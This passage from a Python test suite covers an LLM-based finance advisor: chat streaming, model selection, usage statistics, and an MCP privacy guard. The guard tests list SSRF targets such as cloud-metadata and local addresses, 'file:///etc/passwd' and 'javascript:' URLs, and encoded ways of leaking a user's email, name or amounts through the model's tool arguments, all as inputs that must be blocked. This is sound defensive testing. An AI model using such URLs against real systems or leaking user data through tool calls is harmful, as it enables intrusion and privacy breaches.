            Chunk(final=Final()),
        ]
    ]
    code, events, _ = send(auth_client, "Pytanie", thinking=True)
    assert code == 200
    assert llm.requests[0].think is True
    assert "".join(d["delta"] for e, d in events if e == "thinking") == "Myślę głośno"
    cid = chat_id_of(events)
    detail = auth_client.get(f"/api/advisor/chats/{cid}").json()
    assert detail["thinking"] is True
    assert detail["messages"][1]["thinking"] == "Myślę głośno"
    assert detail["messages"][1]["content"] == "Odpowiedź"


def test_thinking_off_is_the_default_and_asks_the_model_not_to_think(auth_client, llm) -> None:
    llm.turns = [text_turn("Odpowiedź")]
    events = send(auth_client, "Pytanie")[1]
    assert llm.requests[0].think is False
    assert "thinking" not in kinds(events)
    cid = chat_id_of(events)
    detail = auth_client.get(f"/api/advisor/chats/{cid}").json()
    assert detail["thinking"] is False and not detail["messages"][1]["thinking"]


def test_model_without_thinking_support_gets_no_think_flag(auth_client, llm) -> None:
    llm._models = [ModelInfo("plain:7b", False)]
    llm.turns = [text_turn("ok")]
    assert send(auth_client, "x", thinking=True)[0] == 200
    assert llm.requests[0].think is None


def test_leaked_think_tags_are_moved_to_thinking_by_the_client(monkeypatch) -> None:
    lines = [
        {"message": {"content": "<think>rozwa"}},
        {"message": {"content": "żam</think>Wynik"}},
        {
            "message": {"content": ""},
            "done": True,
            "prompt_eval_count": 7,
            "eval_count": 3,
            "total_duration": 2_000_000,
            "load_duration": 1_000_000,
            "eval_duration": 1_000_000,
        },
    ]
    _mock_ollama(monkeypatch, chat_lines=lines)
    client = OllamaLLM("http://ollama.test", 5)
    chunks = list(client.chat(llm_module.ChatRequest("m", [], [], None, 1024)))
    assert "".join(c.thinking for c in chunks) == "rozważam"
    assert "".join(c.text for c in chunks) == "Wynik"
    final = chunks[-1].final
    assert final and (final.stats.prompt_tokens, final.stats.completion_tokens) == (7, 3)


def _mock_ollama(monkeypatch, tags=None, shows=None, chat_lines=None):
    def handler(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/api/tags":
            return httpx.Response(200, json={"models": [{"name": n} for n in (tags or [])]})
        if request.url.path == "/api/show":
            name = json.loads(request.content)["model"]
            return httpx.Response(200, json={"capabilities": (shows or {})[name]})
        if request.url.path == "/api/chat":
            body = "\n".join(json.dumps(x) for x in chat_lines or [])
            return httpx.Response(200, content=body)
        return httpx.Response(404)

    real = httpx.Client
    monkeypatch.setattr(
        llm_module.httpx,
        "Client",
        lambda **kw: real(transport=httpx.MockTransport(handler), **kw),
    )


def test_model_without_tool_support_is_not_offered(monkeypatch) -> None:
    _mock_ollama(
        monkeypatch,
        tags=["qwen3:8b", "gemma3:4b", "qwen3.5:9b"],
        shows={
            "qwen3:8b": ["completion", "tools", "thinking"],
            "gemma3:4b": ["completion"],
            "qwen3.5:9b": ["completion", "tools"],
        },
    )
    models = OllamaLLM("http://ollama.test", 5).models()
    assert [(m.name, m.thinking) for m in models] == [("qwen3:8b", True), ("qwen3.5:9b", False)]


def test_status_lists_models_and_default(auth_client, llm) -> None:
    body = auth_client.get("/api/advisor/status").json()
    assert body["available"] is True
    assert [m["name"] for m in body["models"]] == ["qwen3:8b", "qwen3.5:9b"]
    assert body["models"][0]["thinking"] is True
    assert body["default_model"] == "qwen3:8b"


def test_status_when_ollama_not_running(auth_client, llm) -> None:
    llm.offline = True
    body = auth_client.get("/api/advisor/status").json()
    assert body["available"] is False and body["error"] == OFFLINE and body["models"] == []


def test_status_when_no_tool_capable_model(auth_client, llm) -> None:
    llm._models = []
    body = auth_client.get("/api/advisor/status").json()
    assert body["available"] is False and body["error"] == NO_MODEL


def test_sending_without_ollama_is_503_with_the_offline_text(auth_client, llm, db) -> None:
    llm.offline = True
    code, _, r = send(auth_client, "Cześć")
    assert code == 503 and r.json()["detail"] == OFFLINE
    assert count(db, Chat) == 0


def test_sending_without_tool_capable_model_is_503(auth_client, llm, db) -> None:
    llm._models = []
    code, _, r = send(auth_client, "Cześć")
    assert code == 503 and r.json()["detail"] == NO_MODEL
    assert count(db, Chat) == 0


def test_saved_chats_stay_readable_when_ollama_is_offline(auth_client, llm) -> None:
    llm.turns = [text_turn("odp", stats=Stats(10, 5, 100, 0, 50))]
    cid = chat_id_of(send(auth_client, "pytanie")[1])
    llm.offline = True
    assert auth_client.get(f"/api/advisor/chats/{cid}").status_code == 200
    assert auth_client.get(f"/api/advisor/chats/{cid}/advanced").status_code == 200
    assert auth_client.get("/api/advisor/chats").status_code == 200
    assert auth_client.get("/api/auth/me").status_code == 200  # other pages do not need the LLM


def test_new_chat_uses_the_default_model(auth_client, llm) -> None:
    llm.turns = [text_turn("ok")]
    cid = chat_id_of(send(auth_client, "x")[1])
    assert llm.requests[0].model == "qwen3:8b"
    assert auth_client.get(f"/api/advisor/chats/{cid}").json()["model"] == "qwen3:8b"


def test_change_model_mid_chat_is_used_and_listed_in_advanced_view(auth_client, llm) -> None:
    llm.turns = [text_turn("a"), text_turn("b")]
    cid = chat_id_of(send(auth_client, "pierwsze")[1])
    send(auth_client, "drugie", chat_id=cid, model="qwen3.5:9b")
    assert [r.model for r in llm.requests] == ["qwen3:8b", "qwen3.5:9b"]
    assert auth_client.get(f"/api/advisor/chats/{cid}").json()["model"] == "qwen3.5:9b"
    adv = auth_client.get(f"/api/advisor/chats/{cid}/advanced").json()
    assert adv["usage"]["models"] == ["qwen3:8b", "qwen3.5:9b"]
    assert [c["model"] for c in adv["llm_calls"]] == ["qwen3:8b", "qwen3.5:9b"]


def test_unknown_model_is_422_and_stores_nothing(auth_client, llm, db) -> None:
    code, _, _ = send(auth_client, "x", model="gemma3:4b")
    assert code == 422 and count(db, Chat) == 0


# --- Requirement: Advanced view ---


def test_stats_after_an_answer_with_tools(auth_client, llm) -> None:
    llm.turns = [
        tool_turn("calculate", {"expression": "2+2"}, stats=Stats(100, 10, 1000, 200, 500)),
        text_turn("Cztery", stats=Stats(150, 20, 2000, 0, 1000)),
    ]
    events = send(auth_client, "Ile to 2+2?")[1]
    assert one(events, "done")["usage"] == {"prompt_tokens": 250, "completion_tokens": 30}
    cid = chat_id_of(events)
    adv = auth_client.get(f"/api/advisor/chats/{cid}/advanced").json()
    u = adv["usage"]
    assert u["llm_calls"] == 2
    assert (u["prompt_tokens"], u["completion_tokens"]) == (250, 30)
    assert u["models"] == ["qwen3:8b"]
    assert u["total_ms"] == 3000 and u["eval_ms"] == 1500
    assert Decimal(u["tokens_per_second"]) == Decimal("20.0")
    assert [(t["name"], t["calls"], t["failures"]) for t in u["tools"]] == [("calculate", 1, 0)]
    assert len(adv["llm_calls"]) == 2 and len(adv["tool_calls"]) == 1
    assert [(c["prompt_tokens"], c["completion_tokens"]) for c in adv["llm_calls"]] == [
        (100, 10),
        (150, 20),
    ]


def test_failed_tool_call_counts_as_a_failure_in_stats(auth_client, llm) -> None:
    llm.turns = [tool_turn("calculate", {"expression": "x+1"}), text_turn("ok")]
    cid = chat_id_of(send(auth_client, "licz")[1])
    tools = auth_client.get(f"/api/advisor/chats/{cid}/advanced").json()["usage"]["tools"]
    assert [(t["name"], t["calls"], t["failures"]) for t in tools] == [("calculate", 1, 1)]


def test_raw_request_contains_prompt_snapshot_history_tools_and_options(auth_client, llm) -> None:
    llm.turns = [text_turn("a", stats=Stats(1, 1, 1, 1, 1))]
    cid = chat_id_of(send(auth_client, "Pytanie testowe")[1])
    call = auth_client.get(f"/api/advisor/chats/{cid}/advanced").json()["llm_calls"][0]
    req = call["request"]
    assert req["messages"][0]["role"] == "system" and "Stocky" in req["messages"][0]["content"]
    assert "Dzisiejsza data" in req["messages"][0]["content"]
    assert req["messages"][-1]["content"] == "Pytanie testowe"
    assert {t["function"]["name"] for t in req["tools"]} >= {
        "get_month_summary",
        "spending_by_category",
        "search_transactions",
        "get_portfolio",
        "get_profile",
        "get_quote",
        "calculate",
        "savings_plan",
    }
    assert req["model"] == "qwen3:8b" and req["options"]["num_ctx"] > 0
    assert call["prompt_version"]


def test_very_long_chat_drops_oldest_turns_but_keeps_prompt_snapshot_and_new_message(
    auth_client, llm
) -> None:
    llm.turns = [text_turn("ok") for _ in range(25)]
    cid = None
    for i in range(25):
        body = f"MSG-{i:02d} " + "dłuższy tekst " * 270  # about 3,800 characters
        code, events, _ = send(auth_client, body[:4000], chat_id=cid)
        assert code == 200
        cid = chat_id_of(events)
    last = llm.requests[-1].messages
    assert last[0]["role"] == "system" and "Dzisiejsza data" in last[0]["content"]
    assert last[-1]["role"] == "user" and last[-1]["content"].startswith("MSG-24")
    sent = json.dumps(last, ensure_ascii=False)
    assert "MSG-00" not in sent and "MSG-23" in sent
    assert len(last) < 2 * 25 + 1
    # the raw view shows what was actually sent
    adv = auth_client.get(f"/api/advisor/chats/{cid}/advanced").json()
    stored = json.dumps(adv["llm_calls"][-1]["request"], ensure_ascii=False)
    assert "MSG-00" not in stored and "MSG-24" in stored


def test_advanced_view_of_another_users_chat_is_404(auth_client, other_auth_client, llm) -> None:
    llm.turns = [text_turn("a")]
    cid = chat_id_of(send(auth_client, "x")[1])
    assert other_auth_client.get(f"/api/advisor/chats/{cid}/advanced").status_code == 404


def test_chat_endpoints_expose_no_user_id_or_email(auth_client, llm, user) -> None:
    llm.turns = [text_turn("a")]
    cid = chat_id_of(send(auth_client, "x")[1])
    for path in ("", "/advanced"):
        raw = auth_client.get(f"/api/advisor/chats/{cid}{path}").text
        assert "user_id" not in raw and user.email not in raw


# --- Lifecycle ---


def test_streaming_messages_are_marked_failed_on_startup(
    db: Session, user: User, test_engine
) -> None:
    from sqlalchemy.orm import sessionmaker

    from coffer.advisor import runs

    chat = make_chat(db, user)
    db.add(_message(chat, seq=1))
    db.add(_message(chat, seq=2, role="assistant", content="", status="streaming"))
    db.commit()
    runs.recover(sessionmaker(bind=test_engine))
    db.expire_all()
    statuses = [m.status for m in db.scalars(select(Message).order_by(Message.seq))]
    assert statuses == ["complete", "failed"]


# --- Hardening ---


def test_nul_in_message_or_title_is_422(auth_client, llm, db) -> None:
    assert send(auth_client, "a\x00b")[0] == 422
    assert count(db, Chat) == 0
    llm.turns = [text_turn("ok")]
    cid = chat_id_of(send(auth_client, "Tytuł")[1])
    assert (
        auth_client.patch(f"/api/advisor/chats/{cid}", json={"title": "a\x00b"}).status_code == 422
    )
    assert auth_client.get(f"/api/advisor/chats/{cid}").json()["title"] == "Tytuł"


def test_model_name_over_100_chars_is_422(auth_client, llm, db) -> None:
    assert send(auth_client, "x", model="m" * 101)[0] == 422
    assert count(db, Chat) == 0
    llm.turns = [text_turn("ok")]
    cid = chat_id_of(send(auth_client, "x")[1])
    r = auth_client.patch(f"/api/advisor/chats/{cid}", json={"model": "m" * 101})
    assert r.status_code == 422


def test_patch_with_uninstalled_model_is_422_and_model_unchanged(auth_client, llm) -> None:
    llm.turns = [text_turn("ok")]
    cid = chat_id_of(send(auth_client, "x")[1])
    r = auth_client.patch(f"/api/advisor/chats/{cid}", json={"model": "gemma3:4b"})
    assert r.status_code == 422
    assert "Wybrany model jest niedostępny" in json.dumps(r.json(), ensure_ascii=False)
    assert auth_client.get(f"/api/advisor/chats/{cid}").json()["model"] == "qwen3:8b"
    ok = auth_client.patch(f"/api/advisor/chats/{cid}", json={"model": "qwen3.5:9b"})
    assert ok.status_code == 200 and ok.json()["model"] == "qwen3.5:9b"


def test_no_leaked_run_after_409_and_after_answer_finishes(auth_client, llm) -> None:
    gate = Gate()
    llm.turns = [[gate, Chunk(text="x"), Chunk(final=Final())]]
    t, box = post_in_thread(auth_client, "pierwsze")
    assert gate.reached.wait(10)
    assert send(auth_client, "drugie")[0] == 409
    assert send(auth_client, "trzecie")[0] == 409
    gate.release.set()
    t.join(10)
    assert box["resp"].status_code == 200
    llm.turns = [text_turn("ok")]
    assert send(auth_client, "czwarte")[0] == 200


def test_no_leaked_run_after_a_failed_answer(auth_client, llm) -> None:
    llm.turns = [[LLMError("boom")]]
    send(auth_client, "x")
    llm.turns = [text_turn("ok")]
    assert send(auth_client, "y")[0] == 200


@pytest.mark.parametrize(
    "name,args",
    [
        ("n" * 150, {}),
        ("calculate", {"expression": "1+1\u0000"}),
        ("calculate", '{"expression": "1+1"}'),
        ("calculate", "not json at all"),
        ("calculate", ["a"]),
        ("get_month_summary", {"month": "2026-10\u0000"}),
        ("", {}),
    ],
)
def test_malformed_tool_call_does_not_end_the_answer(auth_client, llm, name, args) -> None:
    llm.turns = [
        [Chunk(final=Final([ToolRequest("c1", name, args)]))],  # type: ignore[arg-type]
        text_turn("Odpowiadam mimo błędu."),
    ]
    code, events, _ = send(auth_client, "x")
    assert code == 200
    done = one(events, "done")
    assert done["status"] == "complete"
    cid = chat_id_of(events)
    msgs = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"]
    assert msgs[1]["content"] == "Odpowiadam mimo błędu."


def test_stop_works_while_the_llm_sends_nothing(auth_client, llm) -> None:
    gate = Gate()
    llm.turns = [[Chunk(text="Częściowa"), gate, Chunk(text=" nigdy"), Chunk(final=Final())]]
    t, box = post_in_thread(auth_client, "pisz")
    assert gate.reached.wait(10)
    cid = auth_client.get("/api/advisor/chats").json()[0]["id"]
    started = time.monotonic()
    assert auth_client.post(f"/api/advisor/chats/{cid}/stop").status_code == 204
    t.join(2.5)
    took = time.monotonic() - started
    stuck = t.is_alive()
    gate.release.set()  # always free the blocked step
    t.join(10)
    assert not stuck and took < 2.5
    events = parse_sse(box["resp"].text)
    assert one(events, "done")["status"] == "stopped"
    msgs = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"]
    assert msgs[1]["status"] == "stopped" and msgs[1]["content"].startswith("Częściowa")
    llm.turns = [text_turn("ok")]
    assert send(auth_client, "dalej", chat_id=cid)[0] == 200


def test_snapshot_and_portfolio_tool_make_no_network_calls_and_write_no_quotes(
    auth_client, llm, db, user, monkeypatch
) -> None:
    import yfinance

    from coffer.market import service as market
    from coffer.market.models import MarketQuote

    def boom(*a, **k):
        raise AssertionError("network or quote-cache access")

    for name in (
        "get_quotes",
        "get_fx_quote",
        "fetch_quotes",
        "store_quotes",
        "_fetch_quote",
        "_fetch_fx_rate",
        "_upsert_quotes",
    ):
        monkeypatch.setattr(market, name, boom)
    monkeypatch.setattr(yfinance, "Ticker", boom)
    market.clear_cache()
    db.add(
        Holding(
            user_id=user.id,
            name="Apple",
            symbol="AAPL",
            asset_class="stock",
            quantity=Decimal("2"),
            purchase_price=Decimal("100.00"),
        )
    )
    db.add(
        Holding(
            user_id=user.id,
            name="Fundusz",
            asset_class="etf",
            quantity=Decimal("1"),
            purchase_price=Decimal("50.00"),
            manual_value=Decimal("60.00"),
        )
    )
    db.commit()
    llm.turns = [tool_turn("get_portfolio", {}), text_turn("ok")]
    code, events, _ = send(auth_client, "Mój portfel")
    assert code == 200
    assert one(events, "tool_result")["status"] == "ok"
    assert one(events, "done")["status"] == "complete"
    assert "Apple" in system_text(llm.requests[0])
    assert count(db, MarketQuote) == 0
    assert market._quote_cache == {} and market._fx_cache == {}


# --- add-portfolio-insights: portfolio_insights tool ---


def _warm_insights(client, fake, *, with_usd=True, with_etf=True) -> None:
    """Fill the global caches through the page endpoint, then cut the network."""
    fake.prices["AAPL"] = {"lastPrice": 120.0, "previousClose": 120.0, "currency": "USD"}
    fake.prices["USDPLN=X"] = {"lastPrice": 3.5, "currency": "PLN"}
    fake.prices["SPY"] = {"lastPrice": 100.0, "previousClose": 100.0, "currency": "PLN"}
    fake.fx_history["USD"] = {dt.date(2026, 6, 2): "4.00"}
    fake.funds["SPY"] = {"top": [("AAPL", "Apple Inc", 0.06)], "sectors": {}}
    if with_usd:
        r = client.post(
            "/api/portfolio/holdings",
            json={"name": "Apple", "symbol": "AAPL", "asset_class": "stock", "quantity": "10",
                  "purchase_price": "100.00", "currency": "USD",
                  "purchase_date": "2026-06-02"},
        )  # fmt: skip
        assert r.status_code == 201
    if with_etf:
        r = client.post(
            "/api/portfolio/holdings",
            json={"name": "SPDR", "symbol": "SPY", "asset_class": "etf", "quantity": "1",
                  "purchase_price": "100.00"},
        )  # fmt: skip
        assert r.status_code == 201
    assert client.get("/api/portfolio/insights").status_code == 200


def _cut_network(monkeypatch) -> list[str]:
    import yfinance

    from coffer.market import service as market

    market.clear_cache()
    calls: list[str] = []

    def boom(symbol, *a, **k):
        calls.append(symbol)
        raise AssertionError("network access from the portfolio_insights tool")

    monkeypatch.setattr(yfinance, "Ticker", boom)
    return calls


def _tool_message_text(request) -> str:
    return "\n".join(m["content"] for m in request.messages if m["role"] == "tool")


def test_portfolio_insights_dominant_market_question(
    auth_client, llm, fake_yf_data, monkeypatch
) -> None:
    _warm_insights(auth_client, fake_yf_data, with_usd=False)
    calls = _cut_network(monkeypatch)
    llm.turns = [tool_turn("portfolio_insights", {}), text_turn("Głównie USA (szacunek).")]
    code, events, _ = send(auth_client, "Na jakim rynku jestem najbardziej wystawiony?")
    assert code == 200
    res = one(events, "tool_result")
    assert res["status"] == "ok"
    payload = json.dumps(res["result"], ensure_ascii=False)
    assert any(s in payload for s in ("Stany", "USA", "United States"))
    assert "szacunek" in payload.lower() or "estimate" in payload.lower()
    assert any(s in _tool_message_text(llm.requests[1]) for s in ("Stany", "USA", "United"))
    assert one(events, "done")["status"] == "complete"
    assert calls == []


def test_portfolio_insights_currency_effect_question(
    auth_client, llm, fake_yf_data, monkeypatch
) -> None:
    _warm_insights(auth_client, fake_yf_data, with_etf=False)
    calls = _cut_network(monkeypatch)
    llm.turns = [tool_turn("portfolio_insights", {}), text_turn("Straciłeś 500,00 zł.")]
    code, events, _ = send(auth_client, "Ile straciłem na kursie dolara?")
    assert code == 200
    res = one(events, "tool_result")
    assert res["status"] == "ok"
    payload = json.dumps(res["result"], ensure_ascii=False)
    assert "-500.00" in payload and "700.00" in payload  # strings from analytics (N04)
    assert "-500.00" in _tool_message_text(llm.requests[1])
    assert calls == []


def test_portfolio_insights_tool_is_listed_and_labelled(auth_client, llm, fake_yf_data) -> None:
    llm.turns = [tool_turn("portfolio_insights", {}), text_turn("ok")]
    events = send(auth_client, "Analiza")[1]
    cid = chat_id_of(events)
    tc = auth_client.get(f"/api/advisor/chats/{cid}").json()["messages"][1]["tool_calls"][0]
    assert tc["name"] == "portfolio_insights" and tc["label"] == "Analizuję portfel"
    assert tc["status"] == "ok"


def test_portfolio_insights_reads_only_the_current_users_data(
    auth_client, other_auth_client, llm, fake_yf_data, monkeypatch
) -> None:
    _warm_insights(other_auth_client, fake_yf_data)
    _cut_network(monkeypatch)
    llm.turns = [tool_turn("portfolio_insights", {}), text_turn("ok")]
    res = one(send(auth_client, "Analiza portfela")[1], "tool_result")
    assert res["status"] == "ok"
    payload = json.dumps(res["result"], ensure_ascii=False)
    assert "AAPL" not in payload and "SPY" not in payload and "-500.00" not in payload


# --- Real Ollama (skipped when it is not running) ---


def _ollama_up() -> bool:
    try:
        return httpx.get("http://localhost:11434/api/tags", timeout=1).status_code == 200
    except httpx.HTTPError:
        return False


@pytest.mark.ollama
@pytest.mark.skipif(not _ollama_up(), reason="Ollama is not running")
def test_real_ollama_round_trip(auth_client) -> None:
    app.dependency_overrides.pop(get_llm, None)
    code, events, _ = send(auth_client, "Powiedz po polsku jedno słowo: cześć.")
    assert code == 200
    assert one(events, "done")["status"] == "complete"
    assert any(e == "text" for e, _ in events)


# --- MCP: privacy guard (add-advisor-mcp) ---

import contextlib  # noqa: E402
import socket  # noqa: E402
import sys  # noqa: E402
from pathlib import Path  # noqa: E402

from fastapi.testclient import TestClient as _TestClient  # noqa: E402

from coffer.advisor.guard import Taint, check_args, check_url  # noqa: E402
from coffer.core.config import get_settings  # noqa: E402
from coffer.main import create_app  # noqa: E402
from tests.conftest import login_as  # noqa: E402

EMAIL = "jan.kowalski@example.com"
NAME = "Jan Kowalski"
LOCAL = "Adres sieci lokalnej"


def make_taint(email=EMAIL, name=NAME, descriptions=(), amounts=()) -> Taint:
    return Taint(
        email=email,
        display_name=name,
        descriptions=list(descriptions),
        amounts=[Decimal(a) for a in amounts],
    )


def blocked(args, taint=None, network=True) -> bool:
    return not check_args(args, taint or make_taint(), network).ok


def test_amount_in_a_search_query_is_blocked_in_every_spelling() -> None:
    taint = make_taint(amounts=["4321.50"])
    for text in (
        "jak zainwestować 4321.50 zł",
        "jak zainwestować 4321,50 zł",
        "jak zainwestować 4 321,50 zł",
        "jak zainwestować 4321 zł",
    ):
        verdict = check_args({"query": text}, taint, True)
        assert not verdict.ok and verdict.reason, text


def test_public_query_is_allowed_even_with_tainted_data() -> None:
    taint = make_taint(descriptions=["BIEDRONKA moja"], amounts=["4321.50"])
    assert check_args({"query": "PKN.WA wiadomości"}, taint, True).ok
    assert check_args({"symbol": "PKN.WA"}, taint, True).ok


def test_amount_must_match_on_whole_number_boundaries() -> None:
    taint = make_taint(amounts=["4321.50"])
    assert not blocked({"query": "kurs 14321 punktów"}, taint)
    assert not blocked({"query": "kurs 43215 punktów"}, taint)


def test_amounts_below_ten_are_not_tainted() -> None:
    assert not blocked({"query": "stopa 7.50 procent"}, make_taint(amounts=["7.50"]))
    assert blocked({"query": "stopa 10 procent"}, make_taint(amounts=["10.00"]))


def test_email_and_display_name_are_blocked_case_insensitively() -> None:
    assert blocked({"query": f"konto {EMAIL.upper()}"})
    assert blocked({"query": "porady dla jan kowalski"})


def test_transaction_description_is_blocked_after_normalisation() -> None:
    taint = make_taint(descriptions=["BIEDRONKA  Warszawa 12"])
    assert blocked({"query": "sklep biedronka warszawa 12 godziny"}, taint)
    assert not blocked({"query": "sklep"}, make_taint(descriptions=["abc"]))  # under 4 chars


def test_guard_does_nothing_for_tools_without_network() -> None:
    taint = make_taint(amounts=["4321.50"])
    assert check_args({"query": "4321.50"}, taint, False).ok


def test_nested_and_list_arguments_are_checked() -> None:
    taint = make_taint(amounts=["4321.50"])
    assert blocked({"filters": {"q": ["a", "kwota 4321.50"]}}, taint)


def test_text_argument_length_limit_200() -> None:
    assert not blocked({"query": "a" * 200})
    verdict = check_args({"query": "a" * 201}, make_taint(), True)
    assert not verdict.ok and verdict.reason


def test_url_argument_length_limit_2000() -> None:
    base = "https://news.example.test/"
    assert not blocked({"url": base + "a" * (1900 - len(base))})
    assert blocked({"url": base + "a" * 2100})


@pytest.fixture
def public_dns(monkeypatch):
    """Hostnames under .example.test resolve to a public IP, `internal.test` to a private one."""
    real = socket.getaddrinfo

    def fake(host, *a, **kw):
        if isinstance(host, str) and host.endswith(".example.test"):
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 0))]
        if host == "internal.test":
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("10.1.2.3", 0))]
        return real(host, *a, **kw)

    monkeypatch.setattr(socket, "getaddrinfo", fake)


@pytest.mark.parametrize(
    "url",
    [
        "http://localhost:11434/api/tags",
        "http://127.0.0.1/",
        "http://192.168.1.1/",
        "http://10.0.0.5/admin",
        "http://169.254.169.254/latest/meta-data",
        "http://[::1]/",
        "http://0.0.0.0/",
        "http://internal.test/",
    ],
)
def test_local_addresses_are_blocked(url, public_dns) -> None:
    verdict = check_url(url)
    assert not verdict.ok and LOCAL in verdict.reason


@pytest.mark.parametrize(
    "url", ["ftp://news.example.test/x", "file:///etc/passwd", "javascript:alert(1)", "not a url"]
)
def test_non_http_urls_are_blocked(url, public_dns) -> None:
    assert not check_url(url).ok


def test_url_with_credentials_is_blocked(public_dns) -> None:
    assert not check_url("https://user:pass@news.example.test/").ok


@pytest.mark.parametrize(
    "args",
    [
        {"url": "https://news.example.test/?e=jan.kowalski%40example.com"},
        {"url": "https://news.example.test/?e=jan.kowalski%40EXAMPLE.com"},
        {"url": "https://news.example.test/?n=Jan+Kowalski"},
        {"url": "https://news.example.test/?n=Jan%20Kowalski"},
    ],
)
def test_encoded_identity_leaks_are_blocked(args) -> None:
    assert blocked(args)


@pytest.mark.parametrize("spelling", ["4,321.50", "4.321,50", "4 321,50", "4321.50"])
def test_amount_thousands_separator_spellings_are_blocked(spelling) -> None:
    assert blocked({"query": f"zainwestować {spelling} zł"}, make_taint(amounts=["4321.50"]))


def test_fullwidth_digit_amount_is_blocked() -> None:
    assert blocked({"query": "zainwestować ４３２１.５０ zł"}, make_taint(amounts=["4321.50"]))


@pytest.mark.parametrize("spelling", ["jan&#64;example.com", "jan＠example.com"])
def test_obfuscated_email_is_blocked(spelling) -> None:
    taint = make_taint(email="jan@example.com")
    assert blocked({"query": f"konto {spelling}"}, taint)


def test_dated_news_url_is_allowed_with_a_tainted_amount() -> None:
    taint = make_taint(amounts=["12.30"])
    url = "https://www.reuters.com/markets/2026/12/11/some-article/"
    assert check_args({"url": url}, taint, True).ok


def test_small_whole_amount_does_not_block_a_dated_url_but_still_blocks_a_query() -> None:
    taint = make_taint(amounts=["18.00"])
    assert check_args({"url": "https://example.com/news/2026/12/18/orlen"}, taint, True).ok
    assert blocked({"query": "co kupić za 18 zł"}, taint)


def test_cached_quote_is_not_offered_while_the_market_server_offers_a_live_one(
    monkeypatch,
) -> None:
    from types import SimpleNamespace

    from coffer.advisor import mcp as mcp_module

    live = SimpleNamespace(
        name="stockatoo-market__get_quote",
        label_pl="Notowanie",
        description="",
        server="stockatoo-market",
        network=True,
        schema={"type": "object"},
    )
    hub = SimpleNamespace(ensure=lambda: None, tools=lambda: [live])
    monkeypatch.setattr(mcp_module, "current_hub", lambda: hub)
    names = set(mcp_module.registry())
    assert "stockatoo-market__get_quote" in names and "get_quote" not in names
    monkeypatch.setattr(mcp_module, "current_hub", lambda: None)
    assert "get_quote" in mcp_module.registry()


def test_percentage_without_user_data_does_not_taint() -> None:
    assert check_args({"query": "inflacja 3.5% w 2026"}, make_taint(), True).ok


def test_cgnat_address_is_blocked() -> None:
    verdict = check_url("http://100.64.0.1/")
    assert not verdict.ok


def test_short_display_name_matches_whole_words_only() -> None:
    taint = make_taint(name="Ann")
    assert check_args({"query": "announcement of results"}, taint, True).ok
    assert not check_args({"query": "porady dla Ann"}, taint, True).ok


def test_unresolvable_host_fails_closed(public_dns) -> None:
    assert not check_url("https://no-such-host.invalid/").ok


def test_public_urls_are_allowed(public_dns) -> None:
    assert check_url("https://news.example.test/a").ok
    assert check_url("http://news.example.test/b?x=1").ok


# --- MCP: hub, registry and loop with a fake FastMCP server over stdio ---

FAKE_SERVER = Path(__file__).parent / "fake_mcp_server.py"
ALL_FAKE_TOOLS = {"news", "fetch", "search", "slow"}


def entry(name, tools, network=False, command=None, args=None, enabled=True) -> dict:
    return {
        "name": name,
        "command": command or sys.executable,
        "args": args if args is not None else [str(FAKE_SERVER)],
        "enabled": enabled,
        "network": network,
        "tools": {t: {"label_pl": f"Etykieta {name}.{t}"} for t in tools},
    }


@pytest.fixture
def mcp_app(tmp_path, monkeypatch, llm, user, public_dns):
    """Start the app (and so the MCP hub) with a config of the given servers; yield a client."""
    stack = contextlib.ExitStack()

    def start(servers: list[dict]) -> TestClient:
        path = tmp_path / "mcp_servers.json"
        path.write_text(json.dumps({"servers": servers}))
        monkeypatch.setenv("COFFER_MCP_CONFIG", str(path))
        get_settings.cache_clear()
        fresh = create_app()
        fresh.dependency_overrides = app.dependency_overrides  # DB and LLM overrides
        client = stack.enter_context(_TestClient(fresh))
        login_as(client, user)
        _wait_for_hub(client, [s["name"] for s in servers if s["enabled"]])
        return client

    yield start
    stack.close()
    get_settings.cache_clear()


def _wait_for_hub(client, names, timeout=30.0) -> None:
    deadline = time.monotonic() + timeout
    servers: dict = {}
    while time.monotonic() < deadline:
        servers = {s["name"]: s for s in client.get("/api/advisor/status").json()["mcp_servers"]}
        if all(
            n in servers and servers[n]["status"] not in ("connecting", "starting") for n in names
        ):
            return
        time.sleep(0.2)
    raise AssertionError(f"MCP hub did not settle: {servers}")


def is_available(server: dict) -> bool:
    return server["status"] in ("available", "dostępny", "ok")


def offered(llm_fake, request_index=0) -> set[str]:
    return {t["function"]["name"] for t in llm_fake.requests[request_index].tools}


def stored_calls(db: Session) -> list[ToolCall]:
    db.expire_all()
    return list(db.scalars(select(ToolCall).order_by(ToolCall.id)))


def test_only_allowlisted_tools_are_offered(mcp_app, llm) -> None:
    client = mcp_app([entry("fakenews", ["news", "search"])])
    llm.turns = [text_turn("ok")]
    cid = chat_id_of(send(client, "Cześć")[1])
    names = {n for n in offered(llm) if "__" in n}
    assert names == {"fakenews__news", "fakenews__search"}
    raw = client.get(f"/api/advisor/chats/{cid}/advanced").json()["llm_calls"][0]["request"]
    assert {t["function"]["name"] for t in raw["tools"] if "__" in t["function"]["name"]} == names


def test_mcp_tool_has_polish_label_and_source_badge_data(mcp_app, llm, db) -> None:
    client = mcp_app([entry("fakenews", ["news"])])
    llm.turns = [tool_turn("fakenews__news", {"symbol": "PKN.WA"}), text_turn("ok")]
    events = send(client, "Wiadomości o Orlenie")[1]
    call = one(events, "tool_call")
    assert call["source"] == "mcp:fakenews" and call["label"] == "Etykieta fakenews.news"
    assert call["args"] == {"symbol": "PKN.WA"}
    assert one(events, "tool_result")["status"] == "ok"
    row = stored_calls(db)[0]
    assert row.source == "mcp:fakenews" and row.args == {"symbol": "PKN.WA"} and row.status == "ok"
    cid = chat_id_of(events)
    adv = client.get(f"/api/advisor/chats/{cid}/advanced").json()
    assert adv["tool_calls"][0]["source"] == "mcp:fakenews"


def test_public_query_to_a_network_tool_runs(mcp_app, llm, db, user, category_id) -> None:
    today = dt.date.today()
    last = (today.replace(day=1) - dt.timedelta(days=1)).replace(day=10)
    add_tx(db, user, last, "-4321.50", category_id("Jedzenie"))
    client = mcp_app([entry("fakeweb", ["search"], network=True)])
    llm.turns = [tool_turn("fakeweb__search", {"query": "PKN.WA wiadomości"}), text_turn("ok")]
    events = send(client, "Co słychać?")[1]
    assert one(events, "tool_result")["status"] == "ok"


def test_amount_from_snapshot_in_a_search_query_is_blocked(
